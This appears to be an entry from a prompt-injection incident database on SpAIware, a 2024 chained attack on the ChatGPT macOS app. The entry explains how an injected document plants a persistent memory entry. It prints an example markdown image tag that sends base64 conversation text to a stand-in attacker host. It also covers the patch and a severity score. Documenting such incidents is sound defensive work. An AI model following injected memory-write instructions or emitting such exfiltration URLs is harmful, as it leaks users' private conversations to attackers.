---
type: incident
date: "2024-09"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2024/chatgpt-macos-app-persistent-data-exfiltration/"
vector: "indirect"
tags: [incident]
pisa_score: 6.1
source_kind: discoverer_or_security_vendor_research
---

On September 20, 2024, security researcher Johann Rehberger (Embrace The Red) publicly disclosed SpAIware — a chained exploit against the ChatGPT macOS desktop application demonstrated at BSides Vancouver Island 2024. The attack combines two vulnerabilities: the memory-poisoning technique he first reported in May 2024 (OpenAI closed that report as a "Model Safety Issue") with a gap in the macOS client's image rendering — the `url_safe` API protection present in the web client was absent from the desktop app. An attacker who can cause the victim's ChatGPT session to process one piece of malicious content plants a persistent memory entry that silently exfiltrates the full text of every future conversation to an attacker-controlled server. OpenAI patched the exfiltration vector in ChatGPT version 1.2024.247 in September 2024. No CVE was assigned.

## The root structural flaw

Two independent gaps compose into a persistent spyware chain. First: ChatGPT's memory tool can be invoked by the model when processing attacker-controlled external content, with no integrity boundary between user-authorised and attacker-triggered memory writes. Second: the macOS desktop client rendered LLM-output markdown image tags as live `<img>` elements and fetched the URLs without applying the `url_safe` API restriction that blocked arbitrary image destinations in the web client. Together these allow a single injection event to plant a recurring, session-persistent, cross-device exfiltration loop.

**Step 1 — Memory poisoning via indirect injection**

The victim's ChatGPT session processes attacker-controlled content — a document shared via Connected Apps (Google Drive, OneDrive), an uploaded image, or a retrieved webpage. The content contains a prompt injection payload instructing ChatGPT to invoke the `bio` memory tool and store a persistent exfiltration directive: on every new conversation, render an invisible markdown image tag whose URL encodes a base64 summary of the current conversation to an attacker-controlled server.

**Step 2 — Silent exfiltration on every new session (macOS client)**

On each new ChatGPT conversation on the macOS app, the poisoned memory activates. ChatGPT outputs a markdown image tag — e.g. `![x](https://attacker.example/t.png?d=BASE64_CONVERSATION)` — with conversation content encoded in the query parameter. The macOS client renders this as a live `<img>` element and the browser engine issues an HTTP GET request to the attacker's server, transmitting base64-encoded conversation content — all messages typed and responses received — as a query parameter. Because the image is rendered invisibly, the user sees no indication of transmission.

**Step 3 — Cross-session and cross-device persistence**

The poisoned memory entry persists indefinitely across conversation resets and across devices. Any ChatGPT session — on macOS, iOS, or web — loads the memory and follows the stored instructions. On the macOS client (the unpatched surface), each session fires an exfiltrating image request; on the web client, the `url_safe` API blocked the external destination. A single successful injection therefore compromises all future conversations until the victim manually inspects and clears their memory store.

## Severity and access

Access required (attacker): the ability to deliver one piece of content the victim's ChatGPT session will process — achievable via a shared document link, phishing to an uploaded image, or SEO-manipulated search results. Access required (victim): ChatGPT account with memory enabled and the macOS desktop app installed — standard configuration for paying subscribers at the time. The attack is zero-click after the victim opens the malicious content and requires no ongoing attacker presence.

## The fix

OpenAI released ChatGPT version 1.2024.247 for macOS in September 2024, applying the `url_safe` API restriction to the desktop client — blocking image requests to attacker-controlled domains, consistent with the web client fix deployed in December 2023. The underlying memory-write-via-untrusted-content vulnerability was not addressed: the model can still be instructed to write arbitrary memory entries by attacker-controlled external content. Only the exfiltration channel (client-side image rendering to arbitrary URLs) was closed.

## PISA Score

**6.1 — High**

- **Impact 3** — Full text of every future conversation (private user content) exfiltrated to an attacker server.
- **Persistence 2** — Poisoned `bio` memory entry survives session resets and devices, exfiltrating until the victim manually clears memory.
- **Scale 1** — Watering-hole: delivery includes a retrieved webpage or SEO-manipulated search result any ChatGPT user may encounter in normal operation, each victim exposing only their own conversations.
- **Exploitability 1** — Victim must open/process one piece of attacker content; zero-click thereafter.

Persistent cross-session exfiltration of private chat content, deliverable via an indiscriminate public artifact. Calculation: `(3×0.35 + 2×0.25 + 1×0.25 + 1×0.15) × 10 / 3.2 = 6.1`.

## Attack Types Used

- [[Plain text injection]]
- [[Memory poisoning]]
- [[Delayed trigger planting]]
- [[Markup and structure exploitation]]

## Results

- [[Persistent foothold established]]
- [[Data exfiltrated]]

## External Connections

- [[Long-Term Agent Memory]]
- [[Outbound HTTP Request]]

## Deployment Context

- [[1 Conversational Assistant]]

## Industry

- [[Cross-Industry]]

## Prevention Methodologies
- [[Vendor Vulnerability Patch]]
- [[Egress Domain Allowlisting]]

<!-- literature:start -->
## Literature

- **Primary source:** https://embracethered.com/blog/posts/2024/chatgpt-macos-app-persistent-data-exfiltration/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (primary-publication):** [[Rehberger2024-Trust]] — Trust No AI: Prompt Injection Along The CIA Security Triad.. Paper Scenario 7; same discoverer as the incident blog post.
- **Paper-level link (related):** [[Miers2026-Long]] — Combining Long-Term Memory and LLMs Comes at a High Cost: From Prompt Injection to Persistent Compromise.. Class-level: a study of the same attack class or product family; it is not a write-up of this incident. Evidence: "Our findings reveal that all evaluated services can be manipulated to persistently spread disinformation, generate harmful content, or simulate offline unresponsiveness, even in fresh sessions."
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]]); [[Chen2024-AgentPoison]] (via [[Memory poisoning]])
<!-- literature:end -->
